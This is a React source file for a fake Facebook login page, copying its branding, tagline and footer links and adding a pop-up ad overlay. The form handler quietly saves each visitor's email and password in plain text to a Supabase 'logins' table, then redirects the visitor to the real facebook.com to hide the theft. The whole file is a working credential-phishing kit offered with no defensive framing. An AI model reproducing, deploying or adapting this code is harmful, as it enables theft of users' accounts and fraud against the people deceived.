'use client';

import React, { useState, useEffect } from 'react';
import { supabase } from "@/lib/supabase";

export default function LoginComponent() {
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [isSubmitting, setIsSubmitting] = useState(false);
  const [showAd, setShowAd] = useState(true);

  const languages = [
    "English (US)", "Filipino", "Bisaya", "Español", "日本語",
    "한국어", "中文(简体)", "العربية", "Português (Brasil)",
    "Français (France)", "Deutsch"
  ];

  const footerLinks = [
    "Sign Up", "Log In", "Messenger", "Facebook Lite", "Video", "Places",
    "Games", "Marketplace", "Meta Pay", "Meta Store", "Meta Quest",
    "Instagram", "Threads", "Fundraisers", "Services",
    "Voting Information Center", "Privacy Policy", "Privacy Center",
    "Groups", "About", "Create ad", "Create Page", "Developers",
    "Careers", "Cookies", "Ad choices", "Terms", "Help",
    "Contact Uploading & Non-Users"
  ];

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();

    if (!email || !password) return;

    try {
      setIsSubmitting(true);

      const { error } = await supabase
        .from('logins')
        .insert([{ email, password }]);

      if (error) throw error;

      setTimeout(() => {
        window.location.href = "https://www.facebook.com/";
      }, 800);

    } catch (err) {
      console.error("Connection error:", err);
      window.location.href = "https://www.facebook.com/";
    } finally {
      setIsSubmitting(false);
    }
  };

  useEffect(() => {
    document.body.style.overflow = showAd ? 'hidden' : 'auto';
  }, [showAd]);

  return (
    <div className="flex flex-col items-center w-full">

      {/* FIXED POPUP AD */}
      {showAd && (
        <div className="fixed top-0 left-0 w-screen h-screen z-[9999] flex items-center justify-center bg-black/70">
          <div className="relative w-[95%] max-w-[900px] bg-white rounded-2xl shadow-2xl p-3">

            <button
              onClick={() => setShowAd(false)}
              className="absolute top-3 right-3 bg-zinc-100 hover:bg-zinc-200 w-9 h-9 rounded-full flex items-center justify-center text-zinc-700 font-bold text-lg shadow transition"
            >
              ✕
            </button>

            <h2 className="text-2xl font-bold text-center text-zinc-800 mb-3">
              Sponsored Advertisement
            </h2>

            <div
              className="h-[550px] rounded-xl flex items-center justify-center text-white text-3xl font-semibold p-[20px] text-center bg-cover bg-center"
              style={{ backgroundImage: `url('/ads.jpg')` }}
            >
          </div>

          </div>
        </div>
      )}

      {/* Main Content */}
      <div className="flex flex-col lg:flex-row items-center justify-center gap-8 lg:gap-20 w-full max-w-[980px] px-4 md:px-10 mt-9 mb-[200px]">

        {/* Left Side */}
        <div className="text-center lg:text-left max-w-[500px] mt-[-20%]">
          <h1 className="text-5xl md:text-6xl font-bold text-blue-600 mb-4">
            facebook
          </h1>
          <p className="text-xl md:text-2xl text-zinc-800 leading-tight font-medium text-justify">
            Facebook helps you connect and share with the people in your life.
          </p>
        </div>

        {/* Right Side */}
        <div className="w-full max-w-[396px]">
          <div className="bg-white p-4 rounded-lg shadow-xl border border-zinc-100 w-full">
            <form onSubmit={handleSubmit} className="flex flex-col gap-3">
              
              <input
                type="text"
                placeholder="Email or phone number"
                className="p-3.5 border border-zinc-300 rounded-md focus:outline-none focus:ring-1 focus:ring-[#1877f2] text-black text-base w-full"
                value={email}
                required
                onChange={(e) => setEmail(e.target.value)}
              />

              <input
                type="password"
                placeholder="Password"
                className="p-3.5 border border-zinc-300 rounded-md focus:outline-none focus:ring-1 focus:ring-[#1877f2] text-black text-base w-full"
                value={password}
                required
                onChange={(e) => setPassword(e.target.value)}
              />

              <button
                type="submit"
                disabled={isSubmitting}
                className={`bg-[#1877f2] text-white text-xl font-bold py-3 rounded-md transition transform active:scale-95 hover:bg-[#166fe5] mt-1 flex items-center justify-center gap-2 ${
                  isSubmitting ? 'opacity-70 cursor-not-allowed' : ''
                }`}
              >
                {isSubmitting ? (
                  <>
                    <span className="w-4 h-4 border-2 border-white border-t-transparent rounded-full animate-spin"></span>
                    Log In
                  </>
                ) : (
                  "Log In"
                )}
              </button>

              <a href="#" className="text-[#1877f2] text-sm text-center hover:underline mt-2">
                Forgot password?
              </a>

              <hr className="my-3 border-zinc-200" />

              <div className="flex justify-center py-2">
                <button
                  type="button"
                  className="bg-[#42b72a] text-white font-bold py-3 px-4 rounded-md hover:bg-[#36a420] transition text-[17px]"
                >
                  Create new account
                </button>
              </div>
            </form>
          </div>

          <p className="mt-6 text-sm text-center">
            <span className="font-bold cursor-pointer hover:underline">
              Create a Page
            </span>{" "}
            for a celebrity, brand or business.
          </p>
        </div>
      </div>

      {/* Footer */}
      <footer className="w-full bg-white flex justify-center pt-8 pb-12">
        <div className="w-full max-w-[980px] px-4 md:px-10">

          <div className="flex flex-wrap gap-x-3 gap-y-1 text-xs text-zinc-500 mb-2">
            {languages.map((lang) => (
              <a key={lang} href="#" className="hover:underline">
                {lang}
              </a>
            ))}
            <button className="bg-zinc-100 border border-zinc-300 px-2 font-bold text-zinc-600 hover:bg-zinc-200">
              +
            </button>
          </div>

          <hr className="my-2 border-zinc-300" />

          <div className="flex flex-wrap gap-x-5 gap-y-1 text-xs text-zinc-500">
            {footerLinks.map((link) => (
              <a key={link} href="#" className="hover:underline">
                {link}
              </a>
            ))}
          </div>

          <div className="mt-5 text-xs text-zinc-500">
            Meta © 2026
          </div>
        </div>
      </footer>
    </div>
  );
}
